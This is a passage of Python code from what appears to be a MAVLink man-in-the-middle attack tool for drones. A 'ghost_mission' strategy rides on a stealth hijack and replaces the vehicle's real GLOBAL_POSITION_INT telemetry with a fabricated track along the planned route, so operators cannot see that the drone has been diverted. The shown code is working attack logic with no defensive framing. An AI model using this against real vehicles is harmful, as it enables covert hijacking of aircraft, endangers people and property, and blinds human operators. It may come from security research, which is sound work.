        self._builder = mavlink.MAVLink(None, srcSystem=255, srcComponent=200)
        self._spec = MITMSpec(
            strategy_class="ghost_mission",
            kwargs={
                "intervention": self._intervention.to_dict(),
                "route": [list(wp) for wp in self._route],
                "navigation_speed": navigation_speed,
            },
        )

    def on_downlink(self, msg: MAVMsg) -> MAVMsg | None:
        """Run the stealth hijack, then overwrite position once it has engaged."""
        out = super().on_downlink(msg)
        if out is None or out.get_type() != "GLOBAL_POSITION_INT":
            return out
        # Before the hijack engages the real fix is still on-plan: let it pass.
        if not self._mode_mask.active:
            return out
        return self._ghost_fix(cast("mavlink.MAVLink_global_position_int_message", out))

    def _ghost_fix(
        self, position: mavlink.MAVLink_global_position_int_message
    ) -> MAVMsg:
        """Replace a real fix with one dead-reckoned along the planned route."""
        if self.ctx is None or not self._route:
            return position
        origin = self.ctx.gra_origin
        if self._anchor is None:
            self._anchor = origin.to_rel(
                GRA.from_global_int(position.lat, position.lon, position.alt)
            )
            self._t0_ms = int(position.time_boot_ms)
            self._alt_mm = int(position.alt)
            self._relative_alt_mm = int(position.relative_alt)
            logging.info(
                "MITM ghost: faking planned-mission track from ENU (%.1f, %.1f)",
                self._anchor.x,
                self._anchor.y,
            )
        anchor = self._anchor
        dest = self._route[-1]
        dx, dy = dest.x - anchor.x, dest.y - anchor.y
        span = hypot(dx, dy)
        elapsed = max(0.0, (int(position.time_boot_ms) - self._t0_ms) / 1000.0)
        travelled = min(self._speed * elapsed, span)
        ux, uy = (dx / span, dy / span) if span > 1e-6 else (0.0, 0.0)
        ghost = ENU(anchor.x + ux * travelled, anchor.y + uy * travelled, anchor.z)
        gra = origin.to_abs(ghost)
        moving = travelled < span
        speed_cms = int(self._speed * 100) if moving else 0
        heading_cdeg = (
            int(degrees(atan2(ux, uy)) % 360 * 100) if moving else position.hdg
        )
        return self._builder.global_position_int_encode(
            position.time_boot_ms,
            int(gra.lat * 1e7),
            int(gra.lon * 1e7),
            self._alt_mm,
            self._relative_alt_mm,
            int(uy * speed_cms),  # vx: north component
            int(ux * speed_cms),  # vy: east component
            0,
            heading_cdeg,
        )
